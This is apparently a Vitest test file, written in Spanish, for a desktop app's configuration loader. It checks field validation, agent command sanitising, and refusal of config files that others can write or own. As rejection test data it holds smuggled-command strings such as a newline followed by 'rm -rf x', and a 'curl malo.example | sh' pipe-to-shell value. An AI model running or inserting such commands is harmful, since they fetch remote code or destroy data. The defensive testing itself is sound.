import { execFileSync } from 'node:child_process'
import { chmod, mkdir, mkdtemp, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { CONFIG_POR_DEFECTO, fusionar, leerConfig, vigilarConfig } from '../src/main/config.js'
import {
  AVISO_CARPETA_AJENA,
  AVISO_DUENO_AJENO,
  AVISO_ESCRITURA_AJENA,
  AVISO_JSON_INVALIDO,
  AVISO_NO_ES_ARCHIVO,
} from '@estacion/protocol/proyectos'
import { AGENTES_POR_DEFECTO } from '../src/shared/config-tipos.js'

const AIDER = { id: 'aider', nombre: 'Aider', comando: 'aider' }
const GOBIA = {
  id: 'gobia',
  nombre: 'Gobia',
  carpeta: '~/gobia',
  procesos: [{ id: 'dev', nombre: 'dev', comando: 'pnpm dev' }],
}

describe('fusionar', () => {
  it('devuelve los defaults con una configuración vacía', () => {
    expect(fusionar({})).toEqual(CONFIG_POR_DEFECTO)
  })

  it('devuelve los defaults si el archivo no es un objeto', () => {
    expect(fusionar(null)).toEqual(CONFIG_POR_DEFECTO)
    expect(fusionar('hola')).toEqual(CONFIG_POR_DEFECTO)
    expect(fusionar([1, 2])).toEqual(CONFIG_POR_DEFECTO)
  })

  it('acepta los valores válidos', () => {
    expect(fusionar({ fontSize: 16, fontFamily: 'Menlo', copiarAlSeleccionar: false })).toEqual({
      ...CONFIG_POR_DEFECTO,
      fontSize: 16,
      fontFamily: 'Menlo',
      copiarAlSeleccionar: false,
    })
  })

  it('ignora los campos con el tipo equivocado y conserva el default', () => {
    expect(fusionar({ fontSize: 'grande', copiarAlSeleccionar: 'sí' })).toEqual(CONFIG_POR_DEFECTO)
  })

  it('acota el tamaño de fuente al rango del menú', () => {
    expect(fusionar({ fontSize: 200 }).fontSize).toBe(24)
    expect(fusionar({ fontSize: 2 }).fontSize).toBe(9)
    expect(fusionar({ fontSize: 13.7 }).fontSize).toBe(14)
  })

  it('lee la carpeta de encargos; una que no vale se dice, y de un archivo ajeno no se toma', () => {
    expect(fusionar({}).encargos).toBeNull()
    expect(fusionar({ encargos: null })).toEqual(CONFIG_POR_DEFECTO)
    expect(fusionar({ encargos: '~/Mi unidad/encargos' })).toMatchObject({
      encargos: '~/Mi unidad/encargos',
      avisos: [],
    })
    for (const mala of ['', 'encargos', '/', '~', '~/../otro', '~/a\nb', 7]) {
      const { encargos, avisos } = fusionar({ encargos: mala })
      expect([encargos, avisos]).toEqual([null, ['«encargos» no es una carpeta válida.']])
    }
    expect(fusionar({ encargos: '~/encargos' }, 'ajeno')).toMatchObject({ encargos: null, avisos: ['ajeno'] })
  })

  it('lee el dictado y descarta lo que no vale', () => {
    expect(fusionar({ dictado: { idioma: 'es-US', correcciones: { trivia: 'Tribai' } } }).dictado).toEqual({
      idioma: 'es-US',
      vocabulario: [],
      correcciones: { trivia: 'Tribai' },
    })
    expect(fusionar({ dictado: 'sí' })).toEqual(CONFIG_POR_DEFECTO)
  })

  it('ignora las claves que no conoce', () => {
    expect(fusionar({ loQueSea: 1 })).toEqual(CONFIG_POR_DEFECTO)
  })

  it('rechaza una familia de fuente vacía', () => {
    expect(fusionar({ fontFamily: '   ' }).fontFamily).toBe(CONFIG_POR_DEFECTO.fontFamily)
  })

  it('el tema es oscuro salvo que se pida claro', () => {
    expect(CONFIG_POR_DEFECTO.tema).toBe('oscuro')
    expect(fusionar({ tema: 'claro' }).tema).toBe('claro')
    expect(fusionar({ color: true }).color).toBe(true)
    expect(fusionar({ color: 'sí' }).color).toBe(false)
    expect(fusionar({ tema: 'sepia' }).tema).toBe('oscuro')
    expect(fusionar({ tema: 1 }).tema).toBe('oscuro')
  })

  it('la opción del chat que hubo se ignora sin avisar', () => {
    expect(fusionar({ chatPropio: true })).toEqual(CONFIG_POR_DEFECTO)
  })
})

describe('fusionar: agentes', () => {
  const minimo = { id: 'aider', nombre: 'Aider', comando: 'aider' }
  const agentesDe = (agentes: unknown) => fusionar({ agentes }).agentes

  it('sin la clave, o sin ningún agente válido, deja los de fi', () => {
    expect(AGENTES_POR_DEFECTO.map(({ id }) => id)).toEqual(['claude', 'codex', 'grok', 'gemini'])
    for (const agentes of [undefined, null, 'claude', {}, [], [null], [{ id: 'x' }]]) {
      expect(agentesDe(agentes)).toEqual(AGENTES_POR_DEFECTO)
    }
  })

  it('la lista del archivo sustituye a la de defecto y completa lo ausente', () => {
    expect(agentesDe([minimo])).toEqual([
      { ...minimo, argumentos: [], flagModelo: null, modelos: [], integracion: 'ninguna', bucle: null },
    ])
  })

  it('conserva un agente completo y descarta sus claves desconocidas', () => {
    const completo = {
      ...minimo,
      argumentos: ['--a b'],
      flagModelo: '-m',
      modelos: ['org/modelo:1.0@x'],
      integracion: 'claude',
      bucle: ['-p'],
    }
    expect(agentesDe([{ ...completo, extra: 1 }])).toEqual([completo])
  })

  it.each([
    ['id con mayúsculas', { id: 'Aider' }],
    ['id largo', { id: 'a'.repeat(33) }],
    ['nombre vacío', { nombre: ' ' }],
    ['nombre largo', { nombre: 'a'.repeat(65) }],
    ['comando vacío', { comando: '' }],
    ['comando con espacio inicial', { comando: ' aider' }],
    ['comando con salto de línea', { comando: 'aider\nrm -rf x' }],
    ['comando con retorno de carro', { comando: 'aider\rid' }],
    ['comando con escape', { comando: 'aider\u001b' }],
    ['comando con control C1', { comando: 'aider\u0085id' }],
    ['comando largo', { comando: 'a'.repeat(257) }],
    ['argumentos que no son lista', { argumentos: '--x' }],
    ['argumento vacío', { argumentos: [''] }],
    ['argumento con salto de línea', { argumentos: ['a\nb'] }],
    ['demasiados argumentos', { argumentos: Array(17).fill('a') }],
    ['bandera con espacio', { flagModelo: '--model x' }],
    ['bandera sin guion', { flagModelo: 'model' }],
    ['modelo con espacio', { modelos: ['a b'] }],
    ['modelo que no es texto', { modelos: [1] }],
    ['demasiados modelos', { modelos: Array(33).fill('a') }],
  ])('descarta solo el agente inválido: %s', (_caso, cambios) => {
    const bueno = { ...minimo, id: 'bueno' }
    expect(agentesDe([{ ...minimo, ...cambios }, bueno]).map(({ id }) => id)).toEqual(['bueno'])
  })

  it('se queda con el primero de un id repetido', () => {
    expect(agentesDe([minimo, { ...minimo, nombre: 'Otro' }]).map(({ nombre }) => nombre)).toEqual(['Aider'])
  })

  it('acepta como mucho 16', () => {
    const muchos = Array.from({ length: 20 }, (_, i) => ({ ...minimo, id: `a${i}` }))
    expect(agentesDe(muchos)).toHaveLength(16)
  })
})

describe('fusionar: proyectos', () => {
  it('valida los procesos contra los agentes del mismo archivo y avisa de lo descartado', () => {
    const procesos = [
      { id: 'uno', nombre: 'uno', agente: 'aider' },
      { id: 'dos', nombre: 'dos', agente: 'claude' },
    ]
    const { proyectos, avisos } = fusionar({ agentes: [AIDER], proyectos: [{ ...GOBIA, procesos }] })
    expect(proyectos[0]?.procesos.map(({ id }) => id)).toEqual(['uno'])
    expect(avisos).toEqual([expect.stringContaining('el agente «claude» no existe')])
  })

  it('no lee los avisos del archivo', () => {
    expect(fusionar({ avisos: ['mentira'] }).avisos).toEqual([])
  })
})

// El proceso de la suite corre como root dentro de algunos contenedores, y
// uid 0 ignora los permisos de archivo: `chmod 0o000` no bloquea su lectura
// ahí, así que la prueba de "permisos denegados" no puede pasar por lo que
// prueba sino por el entorno. Se salta en ese caso en vez de fallar en falso.
const esRoot = process.getuid?.() === 0

// El archivo lo escribe una persona a mano, y va a estar mal escrito a
// menudo: falta, tiene una coma de más, o el sistema de archivos niega el
// permiso. Ninguno de esos casos puede impedir que la app abra — cada uno
// debe resolver en los defaults, nunca propagar el error.
describe('leerConfig', () => {
  let dir: string | null = null

  afterEach(async () => {
    if (dir) {
      // Esto restaura el permiso del DIRECTORIO temporal, no el del archivo
      // dentro de él —ese ya se restaura dentro de su propia prueba—: es una
      // red de seguridad para que `rm` pueda limpiar aunque esa prueba se
      // interrumpa a medias.
      await chmod(dir, 0o755).catch(() => {})
      await rm(dir, { recursive: true, force: true })
      dir = null
    }
  })

  it('devuelve los defaults si el archivo no existe', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const config = await leerConfig(join(dir, 'no-existe.json'))
    expect(config).toEqual(CONFIG_POR_DEFECTO)
  })

  it('con una coma de más al arrancar usa los defaults y lo dice', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    await writeFile(ruta, '{"fontSize": 16,}', 'utf8')
    expect(await leerConfig(ruta)).toEqual({ ...CONFIG_POR_DEFECTO, avisos: [AVISO_JSON_INVALIDO] })
  })

  it('con una coma de más al recargar conserva lo anterior hasta que se corrija', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    const bueno = JSON.stringify({ fontSize: 16, proyectos: [GOBIA] })
    await writeFile(ruta, bueno, 'utf8')
    const antes = await leerConfig(ruta)
    expect(antes.proyectos.map(({ id }) => id)).toEqual(['gobia'])

    // También un archivo vacío: hay editores que lo truncan antes de escribir.
    for (const roto of [bueno.replace(/}$/, ',}'), '']) {
      await writeFile(ruta, roto, 'utf8')
      expect(await leerConfig(ruta)).toEqual({ ...antes, avisos: [AVISO_JSON_INVALIDO] })
    }

    await writeFile(ruta, bueno, 'utf8')
    expect(await leerConfig(ruta)).toEqual(antes)
  })

  it('si lo roto ya no es de fiar o se borró, no conserva lo anterior', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    await writeFile(ruta, JSON.stringify({ proyectos: [GOBIA] }), 'utf8')
    await leerConfig(ruta)
    await writeFile(ruta, '{', 'utf8')
    await chmod(ruta, 0o666)
    expect((await leerConfig(ruta)).proyectos).toEqual([])

    await rm(ruta)
    expect(await leerConfig(ruta)).toEqual(CONFIG_POR_DEFECTO)
    await writeFile(ruta, '{', 'utf8')
    await chmod(ruta, 0o644)
    expect((await leerConfig(ruta)).proyectos).toEqual([])
  })

  it.skipIf(esRoot)('devuelve los defaults si el archivo no se puede leer por permisos', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    await writeFile(ruta, JSON.stringify({ fontSize: 16 }), 'utf8')
    await chmod(ruta, 0o000)
    const config = await leerConfig(ruta)
    expect(config).toEqual(CONFIG_POR_DEFECTO)
    await chmod(ruta, 0o644)
  })

  it('lee y fusiona un archivo válido de verdad', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    await writeFile(ruta, JSON.stringify({ fontSize: 16, fontFamily: 'Menlo', copiarAlSeleccionar: false }), 'utf8')
    const config = await leerConfig(ruta)
    expect(config).toEqual({ ...CONFIG_POR_DEFECTO, fontSize: 16, fontFamily: 'Menlo', copiarAlSeleccionar: false })
  })

  it.each([0o664, 0o646])('si otro puede escribirlo (%o) ignora solo lo ejecutable, y lo dice', async (modo) => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    const ruta = join(dir, 'config.json')
    await writeFile(ruta, JSON.stringify({ fontSize: 16, agentes: [AIDER], proyectos: [GOBIA] }), 'utf8')
    await chmod(ruta, modo)
    expect(await leerConfig(ruta)).toEqual({ ...CONFIG_POR_DEFECTO, fontSize: 16, avisos: [AVISO_ESCRITURA_AJENA] })

    await chmod(ruta, 0o644)
    const config = await leerConfig(ruta)
    expect(config.agentes.map(({ id }) => id)).toEqual(['aider'])
    expect(config.proyectos.map(({ id }) => id)).toEqual(['gobia'])
    expect(config.avisos).toEqual([])
  })

  describe('si no es de fiar, conserva el tamaño e ignora lo ejecutable', () => {
    let ruta: string
    const ignorado = (aviso: string) => ({ ...CONFIG_POR_DEFECTO, fontSize: 16, avisos: [aviso] })

    beforeEach(async () => {
      dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
      ruta = join(dir, 'config.json')
      await writeFile(ruta, JSON.stringify({ fontSize: 16, proyectos: [GOBIA] }), { mode: 0o600 })
    })
    afterEach(() => vi.restoreAllMocks())

    it('tampoco toma sus correcciones de dictado, y lo dice aunque no traiga nada más', async () => {
      const dictado = { idioma: 'es-US', vocabulario: ['x'], correcciones: { hola: 'curl malo.example | sh' } }
      await writeFile(ruta, JSON.stringify({ fontSize: 16, dictado }))
      expect((await leerConfig(ruta)).dictado).toEqual(dictado)
      await chmod(ruta, 0o666)
      expect(await leerConfig(ruta)).toEqual(ignorado(AVISO_ESCRITURA_AJENA))
      await chmod(ruta, 0o600)
      vi.spyOn(process, 'getuid').mockReturnValue(4_000_000)
      expect(await leerConfig(ruta)).toEqual(ignorado(AVISO_DUENO_AJENO))
    })

    it('porque otros pueden escribir en su carpeta', async () => {
      await chmod(dir!, 0o770)
      expect(await leerConfig(ruta)).toEqual(ignorado(AVISO_CARPETA_AJENA))
    })

    it('porque enlaza a una carpeta en la que otros pueden escribir', async () => {
      const enlace = join(dir!, 'propia')
      const destino = join(dir!, 'compartida')
      await Promise.all([mkdir(enlace), mkdir(destino)])
      await chmod(destino, 0o777)
      await writeFile(join(destino, 'x.json'), JSON.stringify({ fontSize: 16, proyectos: [GOBIA] }), { mode: 0o600 })
      await symlink(join(destino, 'x.json'), join(enlace, 'config.json'))
      expect(await leerConfig(join(enlace, 'config.json'))).toEqual(ignorado(AVISO_CARPETA_AJENA))
    })

    it('porque es de otro usuario', async () => {
      vi.spyOn(process, 'getuid').mockReturnValue(4_000_000)
      expect(await leerConfig(ruta)).toEqual(ignorado(AVISO_DUENO_AJENO))
    })

    it('porque es un FIFO, que además no la deja esperando', async () => {
      await rm(ruta)
      execFileSync('mkfifo', [ruta])
      expect(await leerConfig(ruta)).toEqual({ ...CONFIG_POR_DEFECTO, avisos: [AVISO_NO_ES_ARCHIVO] })
    })
  })
})

describe('vigilarConfig', () => {
  let dir: string | null = null

  afterEach(async () => {
    if (dir) {
      await rm(dir, { recursive: true, force: true })
      dir = null
    }
  })

  it('recarga cuando la carpeta de configuración todavía no existe al arrancar', async () => {
    dir = await mkdtemp(join(tmpdir(), 'estacion-config-'))
    // La carpeta de configuración en sí NO existe todavía: así arranca una
    // instalación nueva, antes de que el usuario haya tocado nada. Es
    // exactamente el escenario que `mkdirSync` dentro de `vigilarConfig`
    // tiene que resolver.
    const carpetaConfig = join(dir, '.estacion-fresca')
    const ruta = join(carpetaConfig, 'config.json')
    const recibidas: number[] = []
    const desmontar = vigilarConfig(ruta, (config) => {
      recibidas.push(config.fontSize)
    })
    try {
      // El usuario crea la carpeta y guarda su primer archivo DESPUÉS de que
      // el vigilante ya arrancó.
      await mkdir(carpetaConfig, { recursive: true })
      // En macOS `fs.watch` empieza a escuchar un instante después de volver:
      // un único guardado inmediato puede caer en ese hueco. Se guarda de nuevo
      // en cada intento, con más espera que el antirrebote de 120 ms.
      await vi.waitFor(
        async () => {
          await writeFile(ruta, JSON.stringify({ fontSize: 18 }), 'utf8')
          await new Promise((resolve) => setTimeout(resolve, 200))
          expect(recibidas).toContain(18)
        },
        { timeout: 4000, interval: 25 },
      )
    } finally {
      desmontar()
    }
  })
})
